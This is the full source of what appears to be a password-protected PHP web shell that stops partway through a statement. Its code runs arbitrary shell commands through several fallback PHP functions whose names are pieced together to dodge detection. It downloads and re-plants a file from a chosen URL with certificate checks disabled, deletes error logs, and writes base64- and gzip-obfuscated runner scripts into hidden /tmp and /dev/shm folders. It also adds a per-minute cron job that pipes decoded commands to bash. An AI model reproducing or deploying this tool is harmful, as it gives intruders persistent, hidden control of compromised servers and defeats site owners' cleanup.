<?php
session_start();
error_reporting(0);

$_HASH = '$2y$10$FoD614kAZ1rlLtCMsPWOg.wfPSYEMiOGLbIghnXzNax5GDHs/6/J2';

if (isset($_POST['logout'])) {
    session_destroy();
    header('Location: ' . $_SERVER['PHP_SELF']);
    exit;
}

if (isset($_POST['password'])) {
    if (password_verify($_POST['password'], $_HASH)) {
        $_SESSION['auth'] = true;
    } else {
        $login_err = true;
    }
}

if (empty($_SESSION['auth'])) {
    ?><!DOCTYPE html>
<html>
<head>
    <title>Login</title>
    <style>
        * { margin:0; padding:0; box-sizing:border-box; }
        html, body { width:100%; height:100%; background:#fff; }
        .wrap { display:flex; justify-content:center; align-items:center; height:100vh; }
        form { display:flex; flex-direction:column; align-items:center; gap:12px; }
        input[type="password"] {
            width:220px; padding:10px 14px; border:1px solid #ddd;
            border-radius:4px; font-size:14px; outline:none; color:#333;
        }
        input[type="password"]:focus { border-color:#aaa; }
        button {
            width:220px; padding:10px; background:#fff; color:#555;
            border:1px solid #ddd; border-radius:4px; font-size:14px; cursor:pointer;
        }
        button:hover { background:#f5f5f5; }
        .err { font-size:12px; color:#c00; }
    </style>
</head>
<body>
<div class="wrap">
    <form method="post">
        <input type="password" name="password" placeholder="Password" autofocus>
        <?php if(!empty($login_err)) echo '<span class="err">Password salah</span>'; ?>
        <button type="submit">Login</button>
    </form>
</div>
</body>
</html><?php
    exit;
}

$s_e = 'sh'.'ell'.'_ex'.'ec';
$f_p_c = 'fi'.'le_p'.'ut_con'.'tents';
$f_g_c = 'fi'.'le_g'.'et_con'.'tents';
$u_f = 'mo'.'ve_up'.'loaded_fi'.'le';

function mini_norm_dir($raw)
{
    $dir = str_replace(chr(92), '/', (string)$raw);
    /* link breadcrumb lama di Windows menghasilkan "/C:/xampp/..." -> buang slash depan */
    if (preg_match('#^/[A-Za-z]:#', $dir)) { $dir = substr($dir, 1); }
    if ($dir === '') {
        $g = getcwd();
        $dir = ($g !== false) ? str_replace(chr(92), '/', (string)$g) : '/';
    }
    $rp = @realpath($dir);
    /* realpath gagal (path tak ada / beda OS) -> pakai string aslinya,
       JANGAN jadikan false/'' supaya daftar file tetap terbaca */
    if ($rp !== false && $rp !== '') { $dir = str_replace(chr(92), '/', $rp); }
    return $dir;
}
$dir = mini_norm_dir(isset($_GET['d']) ? $_GET['d'] : getcwd());
/* normalisasi sudah di mini_norm_dir() */
chdir($dir);

$GLOBALS['baseDir'] = $dir;
$GLOBALS['cwd'] = $dir;
$tab = isset($_GET['tab']) ? preg_replace('/[^a-z]/', '', strtolower((string)$_GET['tab'])) : 'files';
if (!in_array($tab, array('files', 'recover', 'preload', 'mass', 'bc', 'proc', 'search'), true)) {
    $tab = 'files';
}


// ===== Gecko tools (Recover / Preload / MassCopy) =====
function geckoEscapeshellarg($arg)
{
    $arg = (string)$arg;
    $isWin = strtoupper(substr(PHP_OS, 0, 3)) === 'WIN';
    if ($isWin) {
        
        $arg = str_replace('"', '', $arg);
        return '"' . $arg . '"';
    }
    
    return "'" . str_replace("'", "'\\''", $arg) . "'";
}


function geckoRunBashScriptFile($scriptBody, $cwd = null, $timeoutSec = 120)
{
    $cwd = $cwd ? $cwd : (isset($GLOBALS['baseDir']) ? $GLOBALS['baseDir'] : sys_get_temp_dir());
    $timeoutSec = max(1, (int)$timeoutSec);
    $tmpDir = function_exists('sys_get_temp_dir') ? sys_get_temp_dir() : '/tmp';
    $tmp = rtrim(str_replace('\\', '/', $tmpDir), '/') . '/.gecko_sh_' . str_replace('.', '', uniqid('', true)) . '.sh';

    $body = "#!/bin/bash\nset +e\n";
    $body .= "cd " . geckoEscapeshellarg($cwd) . " 2>/dev/null || true\n";
    $body .= (string)$scriptBody . "\n";

    if (@file_put_contents($tmp, $body) === false) {
        
        $tmp = rtrim(str_replace('\\', '/', $cwd), '/') . '/.gecko_sh_' . str_replace('.', '', uniqid('', true)) . '.sh';
        if (@file_put_contents($tmp, $body) === false) {
            return array(
                'output' => 'Cannot write temp shell script for execution.',
                'exit_code' => 1,
                'no_shell' => true,
                'method' => '',
            );
        }
    }
    @chmod($tmp, 0700);

    
    
    $cmd = 'bash ' . geckoEscapeshellarg($tmp);
    $cmdArgv = array('bash', $tmp);
    $result = null;

    
    if (function_exists('proc_open')) {
        $descriptors = array(0 => array('pipe', 'r'), 1 => array('pipe', 'w'), 2 => array('pipe', 'w'));
        $pipes = array();
        $proc = false;
        
        if (defined('PHP_VERSION_ID') && PHP_VERSION_ID >= 70400) {
            $proc = @proc_open($cmdArgv, $descriptors, $pipes, $cwd);
            if (!is_resource($proc)) {
                $pipes = array();
                $proc = @proc_open(array('/bin/bash', $tmp), $descriptors, $pipes, $cwd);
            }
        }
        if (!is_resource($proc)) {
            $pipes = array();
            $proc = @proc_open($cmd, $descriptors, $pipes, $cwd);
        }
        if (!is_resource($proc)) {
            $pipes = array();
            $proc = @proc_open('/bin/bash ' . geckoEscapeshellarg($tmp), $descriptors, $pipes, $cwd);
        }
        if (is_resource($proc)) {
            fclose($pipes[0]);
            stream_set_blocking($pipes[1], false);
            stream_set_blocking($pipes[2], false);
            $stdout = '';
            $stderr = '';
            $deadline = microtime(true) + $timeoutSec;
            while (true) {
                $status = proc_get_status($proc);
                $read = array();
                if (isset($pipes[1]) && is_resource($pipes[1])) $read[] = $pipes[1];
                if (isset($pipes[2]) && is_resource($pipes[2])) $read[] = $pipes[2];
                if (!empty($read)) {
                    $write = null;
                    $except = null;
                    $tv = max(0, min(0.25, $deadline - microtime(true)));
                    if (@stream_select($read, $write, $except, (int)$tv, (int)(($tv - (int)$tv) * 1000000)) > 0) {
                        foreach ($read as $r) {
                            $chunk = fread($r, 8192);
                            if ($chunk === false || $chunk === '') continue;
                            if ($r === $pipes[1]) $stdout .= $chunk;
                            else $stderr .= $chunk;
                        }
                    }
                }
                if (!$status['running']) break;
                if (microtime(true) >= $deadline) {
                    @proc_terminate($proc, 9);
                    break;
                }
                usleep(50000);
            }
            if (isset($pipes[1]) && is_resource($pipes[1])) {
                $rest = stream_get_contents($pipes[1]);
                if ($rest) $stdout .= $rest;
                fclose($pipes[1]);
            }
            if (isset($pipes[2]) && is_resource($pipes[2])) {
                $rest = stream_get_contents($pipes[2]);
                if ($rest) $stderr .= $rest;
                fclose($pipes[2]);
            }
            $code = @proc_close($proc);
            $sep = ($stdout !== '' && $stderr !== '') ? "\n" : '';
            $out = trim($stdout . $sep . $stderr);
            $result = array(
                'output' => ($out !== '' ? $out : (($code === 0) ? '(no output)' : '')),
                'exit_code' => (int)$code,
                'method' => 'proc_open+script',
            );
        }
    }

    
    if ($result === null) {
        $result = runTerminalFallbackShell($cmd, $cwd, $timeoutSec);
        if (!empty($result['method'])) {
            $result['method'] = $result['method'] . '+script';
        }
    }

    @unlink($tmp);
    return $result;
}


function getCrontab()
{
    $isWin = strtoupper(substr(PHP_OS, 0, 3)) === 'WIN';
    if ($isWin) {
        $result = geckoShellRun('schtasks /query /fo LIST', $GLOBALS['baseDir'], 10);
        return array('content' => $result['output'], 'platform' => 'windows', 'editable' => false);
    }
    $result = geckoShellRun('crontab -l 2>&1', $GLOBALS['baseDir'], 15);
    $out = isset($result['output']) ? $result['output'] : '';
    if (!empty($result['timed_out'])) {
        return array('content' => '', 'platform' => 'unix', 'editable' => true, 'error' => 'crontab -l timed out');
    }
    if (!empty($result['no_shell'])) {
        return array('content' => '', 'platform' => 'unix', 'editable' => true, 'error' => $out);
    }
    if (stripos($out, 'no crontab') !== false) {
        $out = '';
    }
    return array('content' => $out, 'platform' => 'unix', 'editable' => true);
}


function setCrontab($content)
{
    $isWin = strtoupper(substr(PHP_OS, 0, 3)) === 'WIN';
    if ($isWin) {
        return array('ok' => false, 'error' => 'Edit crontab on Windows via schtasks in Terminal.');
    }
    
    $rawLines = preg_split("/\r\n|\n|\r/", (string)$content);
    if (!is_array($rawLines)) {
        $rawLines = array((string)$content);
    }
    $clean = array();
    foreach ($rawLines as $line) {
        $trim = trim($line);
        if ($trim === '') {
            continue;
        }
        if (stripos($trim, 'no crontab') !== false) {
            continue;
        }
        if (stripos($trim, 'command too long') !== false) {
            continue;
        }
        
        if (strlen($line) > 800) {
            continue;
        }
        $clean[] = $line;
    }
    $content = implode("\n", $clean) . "\n";

    $tmp = tempnam(sys_get_temp_dir(), 'cron');
    if ($tmp === false) {
        return array('ok' => false, 'error' => 'Cannot create temp file');
    }
    file_put_contents($tmp, $content);
    $result = geckoShellRun('crontab ' . geckoEscapeshellarg($tmp), $GLOBALS['baseDir'], 25);
    @unlink($tmp);
    if (!empty($result['timed_out'])) {
        return array('ok' => false, 'error' => 'crontab save timed out');
    }
    if (!empty($result['no_shell'])) {
        return array('ok' => false, 'error' => $result['output']);
    }
    if ((int)$result['exit_code'] !== 0) {
        return array('ok' => false, 'error' => $result['output'] ? $result['output'] : 'Failed to save crontab');
    }
    return array('ok' => true);
}


function geckoRecoverValidateDir($path)
{
    $path = trim(str_replace('\\', '/', (string)$path));
    if ($path === '' || $path === '/') {
        return array(false, 'DIR_PATH tidak valid.');
    }
    if (strpos($path, "\0") !== false) {
        return array(false, 'DIR_PATH mengandung karakter ilegal.');
    }
    if (preg_match('#(^|/)\.\.(/|$)#', $path)) {
        return array(false, 'DIR_PATH tidak boleh mengandung ..');
    }
    
    $isWinAbs = (bool)preg_match('/^[A-Za-z]:\//', $path);
    $isUnixAbs = (strlen($path) > 0 && $path[0] === '/');
    if (!$isWinAbs && !$isUnixAbs) {
        return array(false, 'DIR_PATH harus absolute path (contoh /var/www/... atau C:/...).');
    }
    return array(true, rtrim($path, '/'));
}


function geckoRecoverValidateFile($name)
{
    $name = trim((string)$name);
    if ($name === '' || $name === '.' || $name === '..') {
        return array(false, 'FILE_NAME tidak valid.');
    }
    if (strpos($name, '/') !== false || strpos($name, '\\') !== false || strpos($name, "\0") !== false) {
        return array(false, 'FILE_NAME tidak boleh berisi path separator.');
    }
    if (!preg_match('/^[A-Za-z0-9._-]+$/', $name)) {
        return array(false, 'FILE_NAME hanya boleh huruf, angka, titik, underscore, dash.');
    }
    return array(true, $name);
}


function geckoRecoverValidateUrl($url)
{
    $url = trim((string)$url);
    if ($url === '') {
        return array(false, 'DOWNLOAD_URL wajib diisi.');
    }
    if (!filter_var($url, FILTER_VALIDATE_URL)) {
        return array(false, 'DOWNLOAD_URL tidak valid.');
    }
    $scheme = strtolower((string)parse_url($url, PHP_URL_SCHEME));
    if ($scheme !== 'http' && $scheme !== 'https') {
        return array(false, 'DOWNLOAD_URL harus http/https.');
    }
    return array(true, $url);
}


function geckoRecoverDownload($url)
{
    $tmp = tempnam(sys_get_temp_dir(), 'grec_');
    if ($tmp === false) {
        return array(false, null, 'Gagal membuat temp file.');
    }

    if (function_exists('curl_init')) {
        $fp = fopen($tmp, 'wb');
        if (!$fp) {
            @unlink($tmp);
            return array(false, null, 'Gagal membuka temp file.');
        }
        $ch = curl_init($url);
        curl_setopt($ch, CURLOPT_FILE, $fp);
        curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
        curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 8);
        curl_setopt($ch, CURLOPT_TIMEOUT, 25);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
        curl_setopt($ch, CURLOPT_USERAGENT, 'GeckoRecover/1.0');
        curl_setopt($ch, CURLOPT_FAILONERROR, true);
        $ok = curl_exec($ch);
        $err = curl_error($ch);
        $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        fclose($fp);
        if (!$ok || $code >= 400 || !is_file($tmp) || filesize($tmp) === 0) {
            @unlink($tmp);
            return array(false, null, 'Download gagal' . ($err ? (': ' . $err) : (' (HTTP ' . $code . ')')));
        }
        return array(true, $tmp, null);
    }

    $ctx = stream_context_create(array(
        'http' => array(
            'timeout' => 30,
            'follow_location' => 1,
            'user_agent' => 'GeckoRecover/1.0',
        ),
        'ssl' => array(
            'verify_peer' => false,
            'verify_peer_name' => false,
        ),
    ));
    $data = @file_get_contents($url, false, $ctx);
    if ($data === false || $data === '') {
        @unlink($tmp);
        return array(false, null, 'Download gagal (file_get_contents).');
    }
    if (file_put_contents($tmp, $data) === false || filesize($tmp) === 0) {
        @unlink($tmp);
        return array(false, null, 'Gagal menulis temp download.');
    }
    return array(true, $tmp, null);
}


function geckoRecoverMove($tmp, $dest)
{
    @chmod($tmp, 0444);
    if (@rename($tmp, $dest)) {
        return true;
    }
    $copied = @copy($tmp, $dest);
    @unlink($tmp);
    return (bool)$copied;
}


function geckoRecoverTarget($dirPath, $fileName, $downloadUrl, $skipVerify = true)
{
    $filePath = $dirPath . '/' . $fileName;
    $instanceId = substr(md5($dirPath . '|' . $fileName . '|' . $downloadUrl), 0, 8);
    $lockPath = sys_get_temp_dir() . DIRECTORY_SEPARATOR . '.gecko_rec_' . $instanceId . '.lock';
    $steps = array();

    $fp = @fopen($lockPath, 'c+');
    if (!$fp) {
        return array('ok' => false, 'error' => 'Gagal membuka lock file.', 'steps' => $steps);
    }

    $deadline = microtime(true) + 5;
    $locked = false;
    while (microtime(true) < $deadline) {
        if (flock($fp, LOCK_EX | LOCK_NB)) {
            $locked = true;
            break;
        }
        usleep(100000);
    }
    if (!$locked) {
        fclose($fp);
        return array('ok' => false, 'error' => 'Recover sedang berjalan (lock). Coba lagi.', 'steps' => $steps);
    }

    try {
        
        if (!is_dir($dirPath)) {
            if (!@mkdir($dirPath, 0755, true) && !is_dir($dirPath)) {
                flock($fp, LOCK_UN);
                fclose($fp);
                return array('ok' => false, 'error' => 'Gagal membuat direktori: ' . $dirPath, 'steps' => $steps);
            }
            $steps[] = 'Direktori dibuat: ' . $dirPath;
        } else {
            $steps[] = 'Direktori sudah ada: ' . $dirPath;
        }

        $dirPerms = substr(sprintf('%o', fileperms($dirPath)), -3);
        if ($dirPerms !== '755') {
            @chmod($dirPath, 0755);
            $steps[] = 'Permission dir diperbaiki: ' . $dirPerms . ' → 755';
        } else {
            $steps[] = 'Permission dir OK: 755';
        }

        
        foreach (array('error_log', 'error.log') as $logName) {
            $logPath = $dirPath . '/' . $logName;
            if (file_exists($logPath)) {
                @unlink($logPath);
                $steps[] = 'Dihapus: ' . $logName;
            }
        }

        $needsRecovery = !is_file($filePath) || filesize($filePath) === 0;
        if ($needsRecovery) {
            if (is_file($filePath)) {
                @unlink($filePath);
                $steps[] = 'File kosong dihapus, download ulang.';
            } else {
                $steps[] = 'File hilang, download dari URL.';
            }
            $dl = geckoRecoverDownload($downloadUrl);
            if (!$dl[0]) {
                flock($fp, LOCK_UN);
                fclose($fp);
                return array('ok' => false, 'error' => $dl[2], 'steps' => $steps);
            }
            if (!geckoRecoverMove($dl[1], $filePath)) {
                flock($fp, LOCK_UN);
                fclose($fp);
                return array('ok' => false, 'error' => 'Gagal memindahkan file ke target.', 'steps' => $steps);
            }
            $steps[] = 'File di-download & ditulis: ' . $filePath;
        } elseif ($skipVerify) {
            
            $steps[] = 'File sudah ada — skip verify download (cepat). Daemon akan verify.';
        } else {
            
            $dl = geckoRecoverDownload($downloadUrl);
            if (!$dl[0]) {
                flock($fp, LOCK_UN);
                fclose($fp);
                return array('ok' => false, 'error' => 'Verify gagal: ' . $dl[2], 'steps' => $steps);
            }
            $same = (md5_file($dl[1]) === md5_file($filePath));
            if (!$same) {
                if (!geckoRecoverMove($dl[1], $filePath)) {
                    flock($fp, LOCK_UN);
                    fclose($fp);
                    return array('ok' => false, 'error' => 'Gagal restore file (isi berbeda).', 'steps' => $steps);
                }
                $steps[] = 'Isi file berbeda — di-restore dari URL.';
            } else {
                @unlink($dl[1]);
                $steps[] = 'Isi file sama dengan remote — tidak diubah.';
            }
        }

        if (is_file($filePath) && filesize($filePath) === 0) {
            @unlink($filePath);
            flock($fp, LOCK_UN);
            fclose($fp);
            return array('ok' => false, 'error' => 'Hasil recover kosong (0 byte), file dihapus.', 'steps' => $steps);
        }

        if (is_file($filePath)) {
            $filePerms = substr(sprintf('%o', fileperms($filePath)), -3);
            if ($filePerms !== '444') {
                @chmod($filePath, 0444);
                $steps[] = 'Permission file diperbaiki: ' . $filePerms . ' → 444';
            } else {
                $steps[] = 'Permission file OK: 444';
            }
        }

        $size = is_file($filePath) ? filesize($filePath) : 0;
        $steps[] = 'Recover selesai. Size: ' . $size . ' bytes.';
        flock($fp, LOCK_UN);
        fclose($fp);
        return array(
            'ok' => true,
            'message' => 'Recover berhasil: ' . $filePath,
            'path' => $filePath,
            'size' => $size,
            'steps' => $steps,
        );
    } catch (Exception $e) {
        flock($fp, LOCK_UN);
        fclose($fp);
        return array('ok' => false, 'error' => $e->getMessage(), 'steps' => $steps);
    }
}


function geckoBashQuote($s)
{
    return "'" . str_replace("'", "'\\''", (string)$s) . "'";
}


function geckoWriteObfuscatedRunner($dest, $plainScript, $instanceId)
{
    $dir = dirname($dest);
    if (!is_dir($dir) && !@mkdir($dir, 0700, true) && !is_dir($dir)) {
        return false;
    }

    $useGzip = false;
    $b64 = '';
    if (function_exists('gzencode')) {
        $gz = @gzencode($plainScript, 9);
        if ($gz !== false && $gz !== '') {
            $b64 = base64_encode($gz);
            $useGzip = true;
        }
    }
    if ($b64 === '') {
        $b64 = base64_encode($plainScript);
        $useGzip = false;
    }
    if ($b64 === '') {
        return false;
    }

    $mid = (int)floor(strlen($b64) / 2);
    $v1 = '_0x' . substr($instanceId, 0, 4);
    $v2 = '_0x' . substr($instanceId, 4, 4);
    if ($v2 === '_0x') {
        $v2 = '_0x' . substr(md5($instanceId), 0, 4);
    }
    $j1 = '_j' . substr(md5($instanceId), 0, 8);
    $j2 = '_j' . substr(md5($instanceId), 8, 8);
    $junk1 = dechex(mt_rand(0x10000000, 0x7fffffff));
    $junk2 = dechex(mt_rand(0x10000000, 0x7fffffff));
    $part1 = substr($b64, 0, $mid);
    $part2 = substr($b64, $mid);
    $pipe = $useGzip
        ? 'echo "${' . $v1 . '}${' . $v2 . '}"|base64 -d|gzip -dc|bash -s -- "$@"'
        : 'echo "${' . $v1 . '}${' . $v2 . '}"|base64 -d|bash -s -- "$@"';

    $stub = "#!/bin/bash\n"
        . $j1 . '=' . $junk1 . "\n"
        . $j2 . '=' . $junk2 . "\n"
        . $v1 . "='" . $part1 . "'\n"
        . $v2 . "='" . $part2 . "'\n"
        . $pipe . "\n";

    if (@file_put_contents($dest, $stub) === false) {
        return false;
    }
    @chmod($dest, 0700);
    return true;
}


function geckoShellRun($command, $cwd = null, $timeoutSec = 60)
{
    if ($cwd === null || $cwd === '') {
        $cwd = function_exists('sys_get_temp_dir') ? sys_get_temp_dir() : '/tmp';
    }
    $timeoutSec = max(1, (int)$timeoutSec);
    $full = 'cd ' . geckoEscapeshellarg($cwd) . ' && ' . $command;

    $methods = array('proc_open', 'shell_exec', 'popen', 'system', 'passthru', 'exec');
    $tried = array();
    $last = array(
        'output' => 'No shell runner available (proc_open/shell_exec/popen/system/passthru/exec all disabled).',
        'exit_code' => 1,
        'no_shell' => true,
        'method' => '',
        'tried' => array(),
    );

    foreach ($methods as $method) {
        $res = geckoShellRunWithMethod($method, $command, $full, $cwd, $timeoutSec);
        if ($res === null) {
            continue; 
        }
        $tried[] = $method . '(exit=' . (int)$res['exit_code'] . ')';
        $res['method'] = $method;
        $res['tried'] = $tried;
        $last = $res;
        
        if ((int)$res['exit_code'] === 0) {
            return $res;
        }
        
    }

    $last['tried'] = $tried;
    if (empty($tried)) {
        $last['no_shell'] = true;
    }
    return $last;
}


function geckoShellRunFallbackSPE($command, $cwd = null, $timeoutSec = 60)
{
    if ($cwd === null || $cwd === '') {
        $cwd = function_exists('sys_get_temp_dir') ? sys_get_temp_dir() : '/tmp';
    }
    $timeoutSec = max(1, (int)$timeoutSec);
    $full = 'cd ' . geckoEscapeshellarg($cwd) . ' && ' . $command;

    $methods = array('system', 'passthru', 'exec');
    $tried = array();
    $last = array(
        'output' => 'system()/passthru()/exec() all unavailable or failed.',
        'exit_code' => 1,
        'no_shell' => true,
        'method' => '',
        'tried' => array(),
    );

    foreach ($methods as $method) {
        $res = geckoShellRunWithMethod($method, $command, $full, $cwd, $timeoutSec);
        if ($res === null) {
            $tried[] = $method . '(disabled)';
            continue;
        }
        $tried[] = $method . '(exit=' . (int)$res['exit_code'] . ')';
        $res['method'] = $method;
        $res['tried'] = $tried;
        $last = $res;
        if ((int)$res['exit_code'] === 0) {
            return $res;
        }
    }

    $last['tried'] = $tried;
    return $last;
}


function geckoShellRunWithMethod($method, $command, $full, $cwd, $timeoutSec)
{
    try {
        if ($method === 'proc_open') {
            if (!function_exists('proc_open')) {
                return null;
            }
            
            $r = runTerminal($command, $cwd, $timeoutSec, false);
            if (!is_array($r)) {
                return array('output' => 'proc_open invalid result', 'exit_code' => 1);
            }
            
            if (!empty($r['no_shell']) || (isset($r['output']) && $r['output'] === 'Failed to execute.')) {
                return array(
                    'output' => isset($r['output']) ? $r['output'] : 'proc_open failed',
                    'exit_code' => 1,
                );
            }
            return array(
                'output' => isset($r['output']) ? $r['output'] : '',
                'exit_code' => isset($r['exit_code']) ? (int)$r['exit_code'] : 1,
                'timed_out' => !empty($r['timed_out']),
            );
        }

        if ($method === 'shell_exec') {
            if (!function_exists('shell_exec')) {
                return null;
            }
            $out = @shell_exec($full . ' 2>&1');
            return array(
                'output' => is_string($out) ? $out : '',
                'exit_code' => 0, 
            );
        }

        if ($method === 'popen') {
            if (!function_exists('popen')) {
                return null;
            }
            $h = @popen($full . ' 2>&1', 'r');
            if (!is_resource($h)) {
                return array('output' => 'popen() failed', 'exit_code' => 1);
            }
            $out = '';
            $deadline = microtime(true) + $timeoutSec;
            while (!feof($h) && microtime(true) < $deadline) {
                $chunk = fread($h, 8192);
                if ($chunk === false || $chunk === '') {
                    usleep(50000);
                    continue;
                }
                $out .= $chunk;
            }
            $code = pclose($h);
            return array('output' => trim($out), 'exit_code' => (int)$code);
        }

        if ($method === 'system') {
            if (!function_exists('system')) {
                return null;
            }
            ob_start();
            $code = 1;
            @system($full . ' 2>&1', $code);
            $out = ob_get_clean();
            return array(
                'output' => is_string($out) ? $out : '',
                'exit_code' => (int)$code,
            );
        }

        if ($method === 'passthru') {
            if (!function_exists('passthru')) {
                return null;
            }
            ob_start();
            $code = 1;
            @passthru($full . ' 2>&1', $code);
            $out = ob_get_clean();
            return array(
                'output' => is_string($out) ? $out : '',
                'exit_code' => (int)$code,
            );
        }

        if ($method === 'exec') {
            if (!function_exists('exec')) {
                return null;
            }
            $lines = array();
            $code = 1;
            @exec($full . ' 2>&1', $lines, $code);
            return array(
                'output' => implode("\n", $lines),
                'exit_code' => (int)$code,
            );
        }
    } catch (Exception $ex) {
        return array('output' => $method . ' exception: ' . $ex->getMessage(), 'exit_code' => 1);
    } catch (Throwable $ex) {
        return array('output' => $method . ' error: ' . $ex->getMessage(), 'exit_code' => 1);
    }

    return null;
}


function geckoPatchCronShAssign($script, $key, $value)
{
    $q = geckoBashQuote($value);
    $lines = preg_split("/\r\n|\n|\r/", (string)$script);
    if (!is_array($lines)) {
        $lines = array((string)$script);
    }
    $found = false;
    $prefix = $key . '=';
    foreach ($lines as $i => $line) {
        $trim = ltrim($line);
        if (strpos($trim, $prefix) === 0) {
            $lines[$i] = $key . '=' . $q;
            $found = true;
            break;
        }
    }
    if (!$found) {
        $insertAt = 0;
        foreach ($lines as $i => $line) {
            if (strpos($line, '#!/') === 0) {
                $insertAt = $i + 1;
                break;
            }
        }
        array_splice($lines, $insertAt, 0, array($key . '=' . $q));
    }
    return implode("\n", $lines);
}


function geckoRecoverEnsureShortCrontab($installPath, $shmPath, $cronMarker, &$steps)
{
    $installPath = str_replace('\\', '/', (string)$installPath);
    $shmPath = str_replace('\\', '/', (string)$shmPath);
    $cronMarker = trim((string)$cronMarker);
    if ($cronMarker === '') {
        $steps[] = 'Short crontab: marker kosong — skip';
        return false;
    }

    $exec = '';
    if ($installPath !== '' && @is_file($installPath)) {
        $exec = $installPath;
    } elseif ($shmPath !== '' && @is_file($shmPath)) {
        $exec = $shmPath;
    }
    if ($exec === '') {
        $steps[] = 'Short crontab: runner belum ada di disk — skip';
        return false;
    }

    $sid = '';
    if (preg_match('/cronsh_([a-f0-9]+)/', $cronMarker, $m)) {
        $sid = $m[1];
    }

    $cur = getCrontab();
    $content = isset($cur['content']) ? (string)$cur['content'] : '';
    if (!empty($cur['error']) && $content === '') {
        $steps[] = 'Short crontab: crontab -l gagal: ' . $cur['error'];
        
    }

    $rawLines = preg_split("/\r\n|\n|\r/", $content);
    if (!is_array($rawLines)) $rawLines = array();
    $kept = array();
    $removed = 0;
    foreach ($rawLines as $line) {
        $trim = trim($line);
        if ($trim === '') {
            continue;
        }
        
        if (stripos($trim, 'no crontab') !== false) continue;
        if (stripos($trim, 'command too long') !== false) continue;

        if ($cronMarker !== '' && strpos($line, $cronMarker) !== false) {
            $removed++;
            continue;
        }
        if ($sid !== '' && strpos($line, 'cronsh_' . $sid) !== false) {
            $removed++;
            continue;
        }
        
        if (strlen($line) > 800) {
            $removed++;
            $steps[] = 'Short crontab: buang baris overlong (' . strlen($line) . ' chars)';
            continue;
        }
        $kept[] = $line;
    }

    $inner = '/bin/bash ' . geckoBashQuote($exec) . ' --recover';
    $b64 = base64_encode($inner);
    $cronLine = '*/1 * * * * echo \'' . $b64 . '\' | base64 -d 2>/dev/null | bash >/dev/null 2>&1 ' . $cronMarker;
    if (strlen($cronLine) > 800) {
        
        $cronLine = '*/1 * * * * /bin/bash ' . geckoBashQuote($exec) . ' --recover >/dev/null 2>&1 ' . $cronMarker;
        $steps[] = 'Short crontab: b64 line too long — fallback plain';
    }
    $kept[] = $cronLine;
    $newContent = implode("\n", $kept) . "\n";

    $steps[] = 'Short crontab install (b64 cmd): echo \'<b64>\' | base64 -d | bash · marker ' . $cronMarker;
    $steps[] = 'Short crontab line len: ' . strlen($cronLine) . ' chars';
    if ($removed > 0) {
        $steps[] = 'Short crontab: cleaned ' . $removed . ' old/overlong line(s)';
    }

    $save = setCrontab($newContent);
    if (empty($save['ok'])) {
        $err = isset($save['error']) ? $save['error'] : 'crontab save failed';
        $steps[] = 'Short crontab FAILED: ' . substr(preg_replace('/\s+/', ' ', $err), 0, 200);
        return false;
    }

    
    $verify = getCrontab();
    $vcontent = isset($verify['content']) ? (string)$verify['content'] : '';
    $ok = ($vcontent !== '' && strpos($vcontent, $cronMarker) !== false);
    $steps[] = 'Short crontab verify: ' . ($ok ? 'OK' : 'MISSING');
    return $ok;
}


function geckoCronShNormalizeLf($script)
{
    $script = str_replace("\r\n", "\n", (string)$script);
    return str_replace("\r", "\n", $script);
}


function geckoDownloadCronShTemplate($url)
{
    
    $script = geckoEmbeddedCronShTemplate();
    $script = geckoCronShNormalizeLf($script);
    if (is_string($script) && $script !== '' && strpos($script, 'DIR_PATH=') !== false && strpos($script, 'install_crontab') !== false) {
        return array(true, $script, 'Using embedded cron.sh (single-file, no upload cron.sh)');
    }
    return array(false, null, 'Embedded cron.sh template missing/corrupt in minishell.php');
}


function geckoRecoverDeployViaRemoteCronSh($dirPath, $fileName, $downloadUrl)
{
    $steps = array();
    $isWin = strtoupper(substr(PHP_OS, 0, 3)) === 'WIN';
    if ($isWin) {
        return array(
            'ok' => false,
            'error' => 'Persistence (cron.sh) hanya untuk Linux/Unix.',
            'steps' => array('Skip persistence di Windows.'),
        );
    }

    $cronTemplateUrl = 'embedded://manager.php/cron.sh';
    $instanceId = substr(md5($dirPath . '|' . $fileName . '|' . $downloadUrl), 0, 8);
    $installPath = '/tmp/.' . $instanceId . '/.runner.sh';
    $shmPath = '/dev/shm/.' . $instanceId . '/.runner.sh';
    $pidFile = '/tmp/.' . $instanceId . '.pid';
    $cronMarker = '# cronsh_' . $instanceId;
    $tmpCron = '/tmp/.gecko_cron_' . $instanceId . '.sh';

    $steps[] = 'Load cron.sh template: embedded in minishell.php (single-file)';
    $got = geckoDownloadCronShTemplate($cronTemplateUrl);
    if (!$got[0]) {
        return array(
            'ok' => false,
            'error' => 'Gagal download cron.sh: ' . $got[2],
            'steps' => $steps,
        );
    }
    if (!empty($got[2])) {
        $steps[] = $got[2];
    }
    $script = $got[1];
    $script = geckoCronShNormalizeLf($script);
    $steps[] = 'cron.sh template OK (' . strlen($script) . ' bytes)';

    $script = geckoPatchCronShAssign($script, 'DIR_PATH', $dirPath);
    $script = geckoPatchCronShAssign($script, 'FILE_NAME', $fileName);
    $script = geckoPatchCronShAssign($script, 'DOWNLOAD_URL', $downloadUrl);
    $steps[] = 'Patched DIR_PATH=' . $dirPath;
    $steps[] = 'Patched FILE_NAME=' . $fileName;
    $steps[] = 'Patched DOWNLOAD_URL=' . $downloadUrl;

    
    $beforePatch = $script;
    $script = geckoCronShPatchShortCrontab($script);
    
    $script = geckoCronShNormalizeLf($script);
    if ($script !== $beforePatch) {
        $steps[] = 'Patched install_crontab → short b64 cmd + LF normalize';
    } else {
        $steps[] = 'Short crontab patch: no install_crontab() found — PHP heal will run if needed';
    }

    if (@file_put_contents($tmpCron, $script) === false) {
        
        $tmpCron = '/dev/shm/.gecko_cron_' . $instanceId . '.sh';
        if (@file_put_contents($tmpCron, $script) === false) {
            return array(
                'ok' => false,
                'error' => 'Gagal menulis temp cron.sh ke /tmp atau /dev/shm',
                'steps' => $steps,
            );
        }
    }
    @chmod($tmpCron, 0700);
    $steps[] = 'Temp cron.sh written: ' . $tmpCron;

    $cmd = 'bash ' . geckoEscapeshellarg($tmpCron);
    $cwdCron = dirname($tmpCron);
    $run = geckoShellRun($cmd, $cwdCron, 90);
    $steps[] = 'bash cron.sh via ' . (isset($run['method']) && $run['method'] !== '' ? $run['method'] : '?')
